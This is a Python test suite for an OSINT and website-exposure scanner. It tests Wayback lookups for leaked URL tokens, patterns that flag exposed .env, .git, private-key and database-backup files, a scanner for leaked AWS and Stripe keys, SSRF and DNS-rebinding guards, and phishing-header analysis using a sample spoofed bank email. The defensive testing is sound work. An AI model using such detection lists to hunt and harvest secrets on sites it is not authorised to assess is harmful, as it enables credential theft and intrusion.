        self.assertEqual(pages[("www.example.com", "/search")]["count"], 2)
        self.assertEqual(r["param_names"][0], {"name": "file", "count": 1, "kind": "file"})     # counted per page, ties by name
        self.assertEqual({p["name"]: p["count"] for p in r["param_names"]}, {"file": 1, "id": 1, "next": 1, "q": 1, "sid": 1, "token": 1, "uuid": 1})
        self.assertEqual(len(r["leaks"]), 1)            # one per page and parameter; "zzzz…" and the affiliate "sid" are not secrets
        self.assertEqual(r["leaks"][0]["shown"], "app.example.com/login?token=a8F…")   # the value is not repeated in full
        self.assertEqual(r["scans"], [{"date": "2024-05-05", "url": "https://www.example.com/",
                                       "result": "https://urlscan.io/result/0b1c2d3e-0000-4000-8000-000000000001/", "title": "Example",
                                       "status": "200", "ip": "93.184.216.34"}])
        self.assertFalse(r["params_partial"])
        json.dumps(r)
        calls, get = self.fake_get([("&limit=1", (json.dumps(first).encode(), None))])
        with mock.patch.object(dork, "_http_get", get):
            r = dork.wayback("example.com")
        self.assertTrue(r["first"] and r["unknown"])            # partial answer, failures named
        self.assertTrue(any(x.startswith("archived backup, config and key files:") for x in r["unknown"]))
        slow = (None, "The service is unreachable: TimeoutError: The read operation timed out")
        calls, get = self.fake_get([("&limit=1", (json.dumps(first).encode(), None)), ("ppk", slow)])
        with mock.patch.object(dork, "_http_get", get):
            r = dork.wayback("example.com")
        self.assertTrue(any(x.startswith("archived backup, config and key files: archive.org did not answer in time") for x in r["unknown"]))
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "le")):
            self.assertEqual(dork.wayback("example.com"), {"error": "le"})

    def test_param_pages_edge_cases(self):
        rows = [["20200101000000", "https://a.example.com/x?" + "&".join(f"p{i}=1" for i in range(50))],
                ["2020", "https://a.example.com/y?password=hunter2hunter2"], ["20200101000000"], [],
                ["20200101000000", "https://a.example.com/z?sid=short"], ["20200101000000", "http://[bad/?a=1"],
                ["20200101000000", "https://A.EXAMPLE.COM./q?Token=AbCdEfGh1234ijKL5678"]]
        pages, top, leaks = dork._param_pages(rows, "example.com")
        self.assertEqual(len(pages), 4)
        self.assertEqual([x["param"] for x in leaks], ["password", "Token"])      # "short" is too short to be a secret
        self.assertEqual(leaks[1]["host"], "a.example.com")
        self.assertLessEqual(len(top), 40)

    def test_looks_secret(self):
        yes = [("token", "a8F3kq9ZpL2mXv7RtY4w"), ("sid", "550e8400-e29b-41d4-a716-446655440000"), ("PHPSESSID", "a1b2c3d4e5f6g7h8i9j0k1l2m3"),
               ("password", "hunter2"), ("pwd", "123456"), ("key", "AIzaSyD3x7Q9k2LmNpR4sT6uV8wXyZaBcDeFgHi"),
               ("auth", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc")]
        no = [("sid", "wp_7_1213382"), ("token", "zzzzzzzzzzzzzzzzzzzz"), ("sid", "12345678901234567890"), ("token", "{{token}}"),
              ("password", "pass"), ("password", "password"), ("token", "null"), ("session", "abcdefghijklmnopqrstuv"),
              ("token", "${TOKEN}"), ("pass", ""), ("token", "x" * 3000), ("secret", "AAAAAAAAAAAAAAAA1111111111111111")]
        for k, v in yes: self.assertTrue(dork._looks_secret(k, v), (k, v))
        for k, v in no: self.assertFalse(dork._looks_secret(k, v), (k, v))

    def test_file_kind(self):
        cases = {"https://a.example.com/backup.sql": "database", "https://example.com/db/DUMP.SQL.GZ": "database",
                 "https://example.com/.env": "password or secret", "https://example.com/keys/id_rsa": "private key",
                 "https://example.com/my-passwords.txt": "password or secret", "https://example.com/.git/HEAD": "source control",
                 "https://example.com/img/.DS_Store": "source control", "https://example.com/www.zip": "backup",
                 "https://example.com/index.php.bak": "backup", "https://example.com/web.config": "config",
                 "https://example.com/app/settings.json": "config", "https://example.com/logs/error.log": "log",
                 "https://example.com/a.csv": "spreadsheet", "https://example.com/Report.PDF": "document",
                 "https://example.com/readme.txt": "other", "example.com": "other",
                 # live python.org answers that were sorted wrongly before: a word inside another word does not count
                 "https://bugs.example.com/file1/unicodecoredump.txt": "other", "https://example.com/1.5/configure.1.txt": "other",
                 "https://example.com/doc/configparser.txt": "other", "https://example.com/tsconfig.json": "other",
                 "https://example.com/attachments/moin-editor-backup.txt": "backup", "https://example.com/appsettings.Development.json": "config",
                 "https://bugs.example.com/file17022/chain.pem": "certificate or key", "https://example.com/talks/keynote.key": "certificate or key",
                 "https://example.com/ftp/python-2.7.tgz": "other"}
        for u, kind in cases.items(): self.assertEqual(dork._file_kind(u), kind, u)
        rx = re.compile(dork._FILES_RISKY.split(":", 1)[1])      # what the archive query keeps, read as a full match on the urlkey
        keep = ["org,example)/backup.sql", "org,example)/.env", "org,example)/.git/config", "org,example)/site-backup.tar.gz",
                "org,example)/wwwroot.zip", "org,example)/db_2019.zip", "org,example,dev)/config.json", "org,example)/web.config"]
        drop = ["org,example)/python-2.7.tgz", "org,example)/sitemap.xml.gz", "org,example)/download.php?file=x.pdf",
                "org,example)/readme.txt", "org,example)/feed.xml", "org,example)/dbus-1.2.zip", "org,example)/1.5/configure.1.txt",
                "org,example,bugs)/file11601/unicodecoredump.txt", "org,example)/tsconfig.json"]
        for k in keep + drop:                                 # the query and the sorting agree
            self.assertEqual(bool(rx.fullmatch(k)), dork._file_kind("https://x/" + k.split(")/", 1)[1]) in dork._RISKY_KINDS, k)
        for k in keep: self.assertTrue(rx.fullmatch(k), k)
        for k in drop: self.assertFalse(rx.fullmatch(k), k)

    def test_robots_and_sitemap(self):
        base = TestWebCheck.site("robots")
        TestWebCheck.servers[-1].base = base
        r = dork.robots_check(base, allow_private=True)
        rules = {x["path"]: x for x in r["rules"]}
        self.assertEqual(rules["/admin/"]["agent"], "*, Googlebot")
        self.assertEqual(rules["/admin/"]["interesting"], "admin")
        self.assertEqual(rules["/tmp*.php$"]["url"], base + "/tmp")
        self.assertEqual(rules["/public"]["type"], "allow")
        self.assertEqual(rules["/"]["agent"], "BadBot")
        self.assertEqual(r["total_urls"], 3)
        self.assertEqual(r["urls"][1], base + "/admin/panel")
        self.assertEqual([x["why"] for x in r["interesting_urls"]], ["admin", "backup"])
        self.assertTrue(r["sitemaps"][0].get("index"))
        self.assertIn("error", dork.robots_check(base))                       # private address: refused by default
        self.assertIn("error", dork.robots_check("http://["))
        none = dork.robots_check(TestWebCheck.site("good"), allow_private=True)  # 404 robots, no sitemap
        self.assertEqual((none["rules"], none["total_urls"]), ([], 0))

    def test_tech_fingerprint(self):
        h = FakeHeaders({"Server": "nginx/1.18.0", "X-Powered-By": "PHP/7.4.3", "CF-Ray": "abc",
                         "Set-Cookie": ["PHPSESSID=1; Path=/", "wordpress_logged_in=x"]})
        body = (b'<html><meta name="generator" content="WordPress 6.4.2" />'
                b'<link href="/wp-content/themes/x.css"><script src="/js/jquery-3.6.0.min.js"></script>')
        names = [t["name"] for t in dork.detect_tech(h, body)]
        for n in ("nginx 1.18.0", "PHP 7.4.3", "Cloudflare", "WordPress", "jQuery 3.6.0"):
            self.assertIn(n, names)
        self.assertEqual(names.count("WordPress"), 1)
        self.assertEqual(names.count("PHP 7.4.3") + names.count("PHP"), 2)    # header with version, cookie without
        self.assertEqual(dork.detect_tech(FakeHeaders(), b""), [])
        self.assertEqual(dork.detect_tech(None, b"x" * 10), [])

    def test_web_routes(self):
        seen = []
        with mock.patch.object(dork, "subdomains", lambda d, resolve=False: seen.append(resolve) or {"domain": d, "total": 0, "subdomains": []}):
            st, _, body, _ = dork.web_route("/api/subdomains?q=https://Example.com/x")
            dork.web_route("/api/subdomains?q=example.com&resolve=1")
        self.assertEqual((st, json.loads(body)["domain"]), (200, "example.com"))
        self.assertEqual(seen, [False, True])
        self.assertEqual(dork.web_route("/api/subdomains?q=")[0], 400)
        self.assertEqual(dork.web_route("/api/wayback?q=not a domain")[0], 400)
        with mock.patch.object(dork, "wayback", lambda d: {"error": "le"}):
            self.assertEqual(dork.web_route("/api/wayback?q=example.com")[0], 502)
        self.assertEqual(dork.web_route("/api/robots?q=127.0.0.1")[0], 400)    # private target refused
        taken = [dork._EXT_SLOTS.acquire(blocking=False) for _ in range(4)]
        try:
            self.assertEqual(dork.web_route("/api/subdomains?q=example.com")[0], 429)
        finally:
            for ok_ in taken:
                if ok_: dork._EXT_SLOTS.release()
        v = json.loads(dork.web_route("/api/version")[2])
        self.assertEqual(v, {"version": dork.VERSION, "build": dork.BUILD})
        page = dork.web_route("/")[2].decode()
        self.assertIn(f'const BUILD = "{dork.BUILD}"', page)
        for tab in ("subs", "archive", "robots"):
            self.assertIn(f'data-tab="{tab}"', page); self.assertIn(f'id="tab-{tab}"', page)

    def test_http_get_cache_and_errors(self):
        class R:
            def __init__(self, b): self.b = b
            def read(self, n): return self.b[:n]
            def __enter__(self): return self
            def __exit__(self, *a): pass
        opened = []

        class Opener:
            def open(self, req, timeout=None):
                opened.append(req.full_url)
                if "big" in req.full_url: return R(b"x" * 20)
                if "down" in req.full_url: raise dork.urllib.error.URLError("offline")
                return R(b"ok")
        dork._EXT_CACHE.clear()
        with mock.patch.object(dork.urllib.request, "build_opener", lambda *a: Opener()):
            self.assertEqual(dork._http_get("https://x.test/a"), (b"ok", None))
            self.assertEqual(dork._http_get("https://x.test/a"), (b"ok", None))
            self.assertEqual(len(opened), 1)                                       # second answer from cache
            self.assertEqual(dork._http_get("https://x.test/a", cache=False), (b"ok", None))
            self.assertIn("Response too large", dork._http_get("https://x.test/big", limit=10)[1])
            self.assertIn("offline", dork._http_get("https://x.test/down")[1])
        dork._EXT_CACHE.clear()

    @staticmethod
    def read(path):
        with open(path, "rb") as f: return f.read()

    def test_self_update(self):
        d = tempfile.mkdtemp(); self.addCleanup(shutil.rmtree, d)
        target = os.path.join(d, "dork.py")
        with open(target, "w") as f: f.write("old")
        good = b'VERSION = "99.0"\ndef main(): pass\n'
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (good, None)):
            self.assertEqual(dork.check_update()["status"], "newer")
            ok_, msg = dork.self_update(target)
        self.assertTrue(ok_, msg)
        self.assertEqual(self.read(target), good)
        self.assertEqual(self.read(target + ".bak"), b"old")
        for bad, why in ((b"def main(:\n", "invalid"), (b'print("hi")\n', "not OSINT Vault"), (b"\xff\xfe", "invalid")):
            with mock.patch.object(dork, "_http_get", lambda *a, **k: (bad, None)):
                ok_, msg = dork.self_update(target)
            self.assertFalse(ok_); self.assertIn(why, msg)
        self.assertEqual(self.read(target), good)                                 # never overwritten with junk
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (b'VERSION = "0.1"\ndef main(): pass\n', None)):
            ok_, msg = dork.self_update(target)
        self.assertFalse(ok_); self.assertIn("older", msg)
        with open(os.path.abspath(dork.__file__), "rb") as f: me = f.read()
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (me, None)):
            self.assertEqual(dork.check_update()["status"], "same")
        for variant in (me.replace(b"\r\n", b"\n"), me.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n")):  # LF and CRLF copies
            with mock.patch.object(dork, "_http_get", lambda *a, **k: (variant, None)):
                self.assertEqual(dork.check_update()["status"], "same")
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "offline")):
            self.assertEqual(dork.self_update(target), (False, "offline"))

    def test_cli_flags(self):
        def run(*argv):
            buf = io.StringIO()
            with mock.patch.object(sys, "argv", ["dork.py", *argv]), redirect_stdout(buf):
                rc = dork.cli_main()
            dork.CLI_MODE = False
            return rc, buf.getvalue()
        asked = []
        def subs(d, resolve=False):
            asked.append(resolve)
            return {"domain": d, "total": 2, "active": 1, "interesting": 1, "answered": 1, "resolved": None, "source": "",
                    "sources": [{"name": "crt.sh", "kind": "certificate logs", "url": "", "count": 2, "error": None, "note": None},
                                {"name": "Anubis", "kind": "aggregated", "url": "", "count": 0, "error": "HTTP 503", "note": None}],
                    "subdomains": [{"name": "vpn." + d, "first": "2020-01-01", "last": "2099-01-01", "certs": 1, "wildcard": False,
                                    "active": True, "interesting": "vpn", "sources": ["crt.sh"], "seen_first": "", "seen_last": "",
                                    "ips": [], "resolves": None, "dns": []},
                                   {"name": "old." + d, "first": "", "last": "", "certs": 0, "wildcard": False, "active": False,
                                    "interesting": None, "sources": ["crt.sh", "Anubis"], "seen_first": "2019-01-01",
                                    "seen_last": "2020-02-02", "ips": ["192.0.2.1"], "resolves": False, "dns": []}]}
        with mock.patch.object(dork, "subdomains", subs):
            rc, out = run("--subdomains", "example.com")
            run("--subdomains", "example.com", "--resolve")
        self.assertEqual(rc, 0); self.assertEqual(asked, [False, True])
        for part in ("vpn.example.com", "cert valid", "no cert", "seen 2019-01-01 → 2020-02-02", "192.0.2.1", "no DNS",
                     "1 of 2 answered", "Anubis", "no answer: HTTP 503"):
            self.assertIn(part, out)
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "offline")):
            self.assertEqual(run("--wayback", "example.com")[0], 1)
            self.assertEqual(run("--check-update")[0], 1)
            self.assertEqual(run("--update")[0], 1)
        self.assertEqual(run("--subdomains")[0], 1)
        self.assertEqual(run("--wayback", "no domain")[0], 1)
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (b'VERSION = "99.0"\ndef main(): pass\n', None)):
            self.assertEqual(run("--check-update")[0], 3)
        base = TestWebCheck.site("robots"); TestWebCheck.servers[-1].base = base
        rc, out = run("--robots", base)
        self.assertEqual(rc, 0); self.assertIn("/admin/", out)
        keys = [m[0] for m in dork.MENU if m]
        self.assertEqual(keys[44:51], ["45", "46", "47", "48", "49", "50", "51"])


class TestLinearRegexes(unittest.TestCase):
    """Hostile inputs that would be quadratic for a naive regex stay fast; results do not change."""

    def test_fast_on_hostile_input(self):
        import time
        for f, x in ((dork.defang, "0." * 100000), (dork.extract_iocs, ("a-" * 30 + "a.") * 3000),
                     (dork.lint_dork, "A" * 200000), (dork.lint_dork, "-A" * 100000)):
            t = time.time(); f(x)
            self.assertLess(time.time() - t, 2.0, f.__name__)

    def test_same_results(self):
        self.assertEqual(dork.defang("visit evil.example.com or a@b.hu, file.exe"),
                         "visit evil[.]example[.]com or a[@]b[.]hu, file.exe")
        self.assertEqual(dork.extract_iocs("x.co.uk and _bad.com and @at.com, sub.example.org.")["domain"],
                         ["x.co.uk", "sub.example.org"])
        self.assertEqual(dork.lint_dork("site:example.com filetype:pdf -inurl:login"), [])
        self.assertEqual(dork.lint_dork("http://x.com https://y.com"), [])

    def test_lint_no_longer_skips_the_next_operator(self):
        msgs = " ".join(m for _, m in dork.lint_dork("-site: cache:x"))
        self.assertIn("site: can't be followed by a space", msgs)
        self.assertIn("cache:", msgs)            # the old regex swallowed " c" and never saw cache:
        self.assertEqual(dork.lint_dork('"ftp"ftp: x'), [])     # no "QQftp:" placeholder leak
        self.assertEqual(dork.lint_dork('intitle:"index of" "parent directory"'), [])


class TestWebCheck(unittest.TestCase):
    servers = []

    @classmethod
    def site(cls, mode, tls=None):
        import http.server, threading
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _SiteHandler)
        srv.mode = mode
        if tls: srv.socket = tls.wrap_socket(srv.socket, server_side=True)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        cls.servers.append(srv)
        return f"{'https' if tls else 'http'}://127.0.0.1:{srv.server_address[1]}"

    @classmethod
    def tearDownClass(cls):
        for s in cls.servers: s.shutdown(); s.server_close()

    def titles(self, r):
        return [f["title"] for f in r["findings"]]

    def test_real_flaws_found_with_evidence(self):
        r = dork.web_check(self.site("vuln") + "/", allow_private=True, timeout=5)
        t = " | ".join(self.titles(r))
        for needle in (".git", ".env", "backup.sql", "phpinfo", ".DS_Store", "CORS", "Directory listing",
                       "Content-Security-Policy", "clickjacking", "session", "X-Powered-By", "plaintext"):
            self.assertIn(needle, t)
        self.assertEqual(r["grade"], "F")
        git = next(f for f in r["findings"] if ".git" in f["title"])
        self.assertEqual(git["level"], "high")
        self.assertIn("ref: refs/heads/main", git["evidence"])
        self.assertTrue(git["url"].endswith("/.git/HEAD"))
        for f in r["findings"]:
            self.assertTrue(f["evidence"] and f["fix"] and f["url"].startswith("http"), f)
        for needle in (".git/config", ".env.production", "Private SSH key", "backup.zip", "Laravel", "phpMyAdmin",
                       "Directory listing: /uploads/", "Password field on a plaintext", "Outdated jQuery 1.12.4",
                       "integrity check (SRI)", "Outdated PHP 7.4"):
            self.assertIn(needle, t)
        self.assertNotIn("Mixed content", t)                     # canonical link is not a loaded resource
        sri = next(f for f in r["findings"] if "SRI" in f["title"])
        self.assertIn("code.jquery.com/jquery-1.12.4.min.js", sri["evidence"])
        for needle in ("swagger.json", "GraphQL introspection", "admin login (/admin/)", "AWS access key",
                       "Stripe live secret key", "Source map", "Internal network IP", "Telltale HTML comment"):
            self.assertIn(needle, t)
        aws = next(f for f in r["findings"] if "AWS" in f["title"])
        self.assertNotIn(FAKE_AWS_KEY, aws["evidence"])            # masked: the report never repeats the secret
        self.assertTrue(aws["url"].endswith("/static/app.js"))
        intel = r["intel"]
        self.assertIn("dev@vuln.example", intel["emails"]); self.assertEqual(intel["private_ips"], ["10.1.2.3"])
        self.assertEqual(intel["favicon"]["size"], 72); self.assertIsInstance(intel["favicon"]["mmh3"], int)
        self.assertEqual(intel["secrets"], 2)
        tech = {x["name"]: x["evidence"] for x in r["tech"]}
        self.assertEqual(tech["nginx 1.18.0"], "Server: nginx/1.18.0")
        self.assertEqual(tech["PHP 7.4.3"], "X-Powered-By: PHP/7.4.3")
        self.assertIn("WordPress 5.8.1", tech["WordPress"])

    def test_catch_all_site_gives_no_false_file_findings(self):
        r = dork.web_check(self.site("catchall") + "/", allow_private=True, timeout=5)
        urls = [f["url"] for f in r["findings"]]
        for path, *_ in dork.WEBCHECK_PROBES:
            self.assertFalse(any(u.endswith(path) for u in urls), path)
        self.assertTrue(any("No public sensitive files" in x for x in r["passed"]))

    def test_good_site(self):
        r = dork.web_check(self.site("good") + "/start", allow_private=True, timeout=5)
        self.assertEqual([st for st, _ in r["chain"]], [301, 200])
        self.assertEqual(self.titles(r), ["The site runs over plaintext HTTP"])   # only plain HTTP remains
        self.assertIn("Has a Content-Security-Policy", r["passed"])

    @unittest.skipUnless(shutil.which("openssl"), "openssl not installed")
    def test_invalid_certificate(self):
        import ssl
        d = tempfile.mkdtemp()
        key, crt = os.path.join(d, "k.pem"), os.path.join(d, "c.pem")
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key, "-out", crt,
                        "-days", "2", "-subj", "/CN=localhost"], check=True, capture_output=True)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.load_cert_chain(crt, key)
        r = dork.web_check(self.site("good", ctx) + "/", allow_private=True, timeout=5)
        f = r["findings"][0]
        self.assertEqual((f["level"], f["title"]), ("high", "Invalid TLS certificate"))
        self.assertIn("self", f["evidence"])
        self.assertIn("Missing HSTS header", self.titles(r))       # headers still checked

    def test_private_targets_refused(self):
        for u in ("http://127.0.0.1:1/", "localhost", "http://10.0.0.1/", "http://[::1]/", "http://169.254.169.254/"):
            self.assertIn("Non-public address", dork.web_check(u)["error"], u)
        for u in ("", "not a url", "http://x", "http://x.com:99999/"):
            self.assertIn("error", dork.web_check(u))

    def test_redirect_to_private_refused(self):
        import http.server, threading

        class R(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a): pass
            def do_GET(self):
                self.send_response(302); self.send_header("Location", "http://10.1.2.3/admin"); self.end_headers()
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), R)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.servers.append(srv)
        # pretend 127.0.0.1 is public: the redirect target 10.1.2.3 must still be refused (checked on every hop)
        real = dork._wc_check_host
        with mock.patch.object(dork, "_wc_check_host", lambda h: (["127.0.0.1"], None) if h == "127.0.0.1" else real(h)):
            r = dork.web_check(f"http://127.0.0.1:{srv.server_address[1]}/")
        self.assertIn("Non-public address (10.1.2.3)", r["error"])

    def test_dns_rebinding_pinned(self):
        """The connection goes to the address that passed the check, never to a second DNS answer."""
        import http.server, threading, socket as so
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _SiteHandler); srv.mode = "good"
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.servers.append(srv)
        answers = []

        def fake_getaddrinfo(host, *a, **k):     # 1st answer public, every later one private (rebinding)
            answers.append(host)
            ip = "93.184.216.34" if len(answers) == 1 else "127.0.0.1"
            return [(so.AF_INET, so.SOCK_STREAM, 6, "", (ip, 0))]
        with mock.patch("socket.getaddrinfo", fake_getaddrinfo), \
                mock.patch.object(dork.urllib.request, "getproxies", lambda: {}):
            st, h, body, e = dork._wc_fetch(f"http://rebind.example:{srv.server_address[1]}/", False, 3)
        self.assertIsNone(st)
        self.assertIn("Non-public address (127.0.0.1)", e)

    def test_malformed_urls_never_crash(self):
        """'http://[' is not a valid URL: clean error, no exception -- also from a hostile redirect."""
        self.assertIn("error", dork.web_check("http://["))
        self.assertIn("error", dork.web_check("http://[::1"))
        self.assertEqual(dork.web_route("/api/webcheck?u=" + urllib.parse.quote("http://["))[0], 400)
        self.assertEqual(dork.extract_iocs("see http://[ now")["url"], ["http://["])
        hops = iter([(301, {"Location": "http://[bad"}, b"", None)])
        with mock.patch.object(dork, "_wc_fetch", lambda *a, **k: next(hops)):
            chain, resp, url, err = dork._wc_follow("https://example.com/", False, 3)
        self.assertIsNone(resp)
        self.assertIn("Invalid redirect", err)

    def test_pinned_socket_tries_every_address(self):
        """An unreachable first address (e.g. IPv6 on an IPv4-only network) must not fail the check."""
        import socket as so
        tried = []

        def fake_connect(addr, timeout=None):
            tried.append(addr[0])
            if addr[0] == "2001:db8::1":
                raise OSError(101, "Network is unreachable")
            return "sock"
        with mock.patch.object(dork, "_wc_check_host", lambda h: (["2001:db8::1", "93.184.216.34"], None)), \
                mock.patch.object(so, "create_connection", fake_connect):
            self.assertEqual(dork._pinned_socket("x.example", 443, 3), "sock")
        self.assertEqual(tried, ["2001:db8::1", "93.184.216.34"])
        with mock.patch.object(dork, "_wc_check_host", lambda h: (["2001:db8::1"], None)), \
                mock.patch.object(so, "create_connection", fake_connect):
            self.assertRaises(OSError, dork._pinned_socket, "x.example", 443, 3)
        def refuse(addr, timeout=None):
            raise OSError(111 if "." in addr[0] else 101, "Connection refused" if "." in addr[0] else "Network is unreachable")
        with mock.patch.object(dork, "_wc_check_host", lambda h: (["2001:db8::1", "93.184.216.34"], None)), \
                mock.patch.object(so, "create_connection", refuse):
            with self.assertRaises(OSError) as cm:
                dork._pinned_socket("x.example", 443, 3)
        self.assertIn("93.184.216.34: Connection refused", str(cm.exception))      # the real cause is not hidden

    def test_web_route_and_cli(self):
        base = self.site("vuln")
        self.assertEqual(dork.web_route("/api/webcheck?u=" + urllib.parse.quote(base + "/"))[0], 400)  # private: refused
        with mock.patch.dict(os.environ, {"OSINT_VAULT_WEBCHECK_PRIVATE": "1"}):
            st, _, body, _ = dork.web_route("/api/webcheck?u=" + urllib.parse.quote(base + "/"))
        self.assertEqual(st, 200)
        d = json.loads(body)
        self.assertEqual(d["grade"], "F")
        self.assertEqual(d["chain"][0]["status"], 200)
        dork._WEBCHECK_LOCK.acquire()
        try:
            self.assertEqual(dork.web_route("/api/webcheck?u=example.com")[0], 429)
        finally:
            dork._WEBCHECK_LOCK.release()
        self.assertEqual(dork.web_route("/api/webcheck")[0], 400)
        r = run(["--webcheck", base + "/"])
        self.assertEqual(r.returncode, 2)                     # 2 = high-severity flaw found
        out = r.stdout.decode("utf-8")
        self.assertIn("Evidence:", out)
        self.assertIn(base + "/.git/HEAD", out)
        self.assertEqual(run(["--webcheck", "not a url"]).returncode, 1)
        self.assertEqual(run(["--webcheck"]).returncode, 1)


class TestMoreTools(unittest.TestCase):
    """Password, e-mail headers, coordinates, crypto, IBAN, image search, User-Agent, evidence."""

    def api(self, path):
        st, _, body, _ = dork.web_route(path)
        return st, json.loads(body)

    def test_password_strength(self):
        self.assertEqual(dork.password_strength("password")["score"], 0)
        self.assertEqual(dork.password_strength("qwerty1990")["score"], 0)
        self.assertEqual(dork.password_strength("Jelszo")["score"], 0)       # "jelszo" is common
        strong = dork.password_strength("Korte-Alma-Bicikli-42!")       # three words: rated as words (≈63 bits), not as 22 letters
        self.assertEqual((strong["score"], strong["bits"]), (3, 62.6))
        self.assertIn("passphrase of 3 words", strong["notes"][0])
        for pw, score in (("correct horse battery staple", 0), ("árvíztűrő tükörfúrógép", 0),   # famous: in every cracking list
                          ("Elephant2024!", 0), ("Summer1999Dog!", 1),           # a word + a year + a symbol is what rules try first
                          ("piano yellow castle river", 3),                     # four random words ≈ 62 bits, not 140
                          ("xkqzvmtb", 2), ("9f8G!kq2@Lm#4Zx", 4)):             # random characters keep the per-character estimate
            self.assertEqual(dork.password_strength(pw)["score"], score, pw)
        self.assertLess(dork.password_strength("piano yellow castle river")["bits"], 70)
        self.assertEqual(dork.password_strength("")["label"], "empty")
        self.assertTrue(any("year" in n for n in dork.password_strength("Viktor#1987xyz")["notes"]))
        self.assertTrue(any("sequence" in n for n in dork.password_strength("Zk!abcd9Qp")["notes"]))

    def test_pwned_range_only_sends_prefix(self):
        seen = {}

        def fake(url, timeout=25.0, limit=0, cache=True, headers=None):
            seen["url"], seen["headers"] = url, headers
            return b"0018A45C4D1DEF81644B54AB7F969B88D65:3\r\n00D4F6E8FA6EECAD2A3AA415EEC418D38EC:0\r\nbad line\r\n", None
        with mock.patch.object(dork, "_http_get", fake):
            r = dork.pwned_range("abcde")
        self.assertEqual(seen["url"], "https://api.pwnedpasswords.com/range/ABCDE")
        self.assertEqual(seen["headers"], {"Add-Padding": "true"})
        self.assertEqual(r["suffixes"], {"0018A45C4D1DEF81644B54AB7F969B88D65": 3})   # padding rows (count 0) dropped
        self.assertIn("error", dork.pwned_range("abcd"))
        self.assertIn("error", dork.pwned_range("ghijk"))
        with mock.patch.object(dork, "_http_get", fake):
            self.assertEqual(self.api("/api/pwned?prefix=ABCDE")[0], 200)
        self.assertEqual(self.api("/api/pwned?prefix=ABCD")[0], 400)

    def test_password_check_matches_suffix(self):
        import hashlib
        h = hashlib.sha1(b"hunter2").hexdigest().upper()
        with mock.patch.object(dork, "pwned_range", lambda p: {"prefix": p, "suffixes": {h[5:]: 17}}):
            self.assertEqual(dork.password_check("hunter2")["pwned"], 17)
        with mock.patch.object(dork, "pwned_range", lambda p: {"error": "x"}):
            r = dork.password_check("hunter2")
            self.assertIsNone(r["pwned"]); self.assertEqual(r["pwned_error"], "x")

    PHISH = ("Received: from mail.evil.example (mail.evil.example [185.12.33.7]) by mx.google.com; Mon, 2 Dec 2024 10:00:05 +0000\n"
             "Received: from [192.168.1.10] (unknown [192.168.1.10]) by mail.evil.example; Mon, 2 Dec 2024 10:00:00 +0000\n"
             "Authentication-Results: mx.google.com; spf=softfail smtp.mailfrom=evil.example; dkim=none; dmarc=fail header.from=x\n"
             "From: \"OTP Bank <info@otpbank.hu>\" <noreply@evil.example>\nReply-To: help@other.example\n"
             "Return-Path: <bounce@evil.example>\nTo: v@example.com\nSubject: Zarolva\nDate: Mon, 2 Dec 2024 10:00:00 +0000\n\nbody\n")

    def test_email_headers_phishing(self):
        r = dork.parse_email_headers(self.PHISH)
        self.assertEqual(r["auth"], {"spf": "softfail", "dkim": "none", "dmarc": "fail"})
        self.assertEqual(r["sender_ip"], "185.12.33.7")                     # first public hop, not the LAN one
        self.assertEqual([h["ip"] for h in r["hops"]], ["192.168.1.10", "185.12.33.7"])
        self.assertEqual(r["hops"][1]["delay"], 5.0)
        w = " ".join(r["warnings"])
        for part in ("DMARC", "SPF", "Reply-To", "info@otpbank.hu"):
            self.assertIn(part, w)
        st, d = self.api("/api/mailheaders?text=" + urllib.parse.quote(self.PHISH))
        self.assertEqual(st, 200); self.assertEqual(d["sender_ip"], "185.12.33.7")

    def test_email_headers_clean_and_odd(self):
        clean = ("Received: from a.example.com ([8.8.4.4]) by mx.example.org; Mon, 2 Dec 2024 10:00:00 +0000\n"
                 "Authentication-Results: mx; spf=pass; dkim=pass header.d=example.com; dmarc=pass\n"
                 "DKIM-Signature: v=1; d=example.com; s=s1\nFrom: Anna <anna@example.com>\nDate: Mon, 2 Dec 2024 10:00:00 +0000\n\n")
        r = dork.parse_email_headers(clean)
        self.assertEqual(r["warnings"], []); self.assertEqual(r["dkim_domain"], "example.com")
        back = ("Received: from b ([8.8.8.8]) by c; Mon, 2 Dec 2024 09:00:00 +0000\n"
                "Received: from a ([1.1.1.1]) by b; Mon, 2 Dec 2024 10:00:00 +0000\nFrom: x@y.z\nDate: Mon, 2 Dec 2099 10:00:00 +0000\n\n")
        w = " ".join(dork.parse_email_headers(back)["warnings"])
        self.assertIn("earlier", w); self.assertIn("future", w)
        self.assertIsNone(dork.parse_email_headers(""))
        for junk in ("x" * 50000, "Received: from\n\n", "From: <>\nDate: nonsense\nReceived: ;;;\n\n", "\r\n\r\n:", "A: [999.1.1.1]\n",
                     'From: "x <a@b.c>" <d@e.f>\n\t\ud800Z)\nSubject: \udfff\n'):    # lone surrogates, as JSON can carry them
            dork.parse_email_headers(junk)                                    # never raises
        self.assertEqual(self.api("/api/mailheaders?text=")[0], 400)

    def test_coordinates(self):
        pts = dork.parse_coords("47°29'52.4\"N 19°02'24.7\"E")
        self.assertAlmostEqual(pts[0][0], 47.4979, places=3); self.assertAlmostEqual(pts[0][1], 19.0402, places=3)
        self.assertEqual(dork.parse_coords("https://www.google.com/maps/@47.4979,19.0402,15z"), [(47.4979, 19.0402)])
        self.assertEqual(dork.parse_coords("https://www.openstreetmap.org/#map=17/47.4979/19.0402"), [(47.4979, 19.0402)])
        self.assertEqual(dork.parse_coords("-33.8688, 151.2093"), [(-33.8688, 151.2093)])
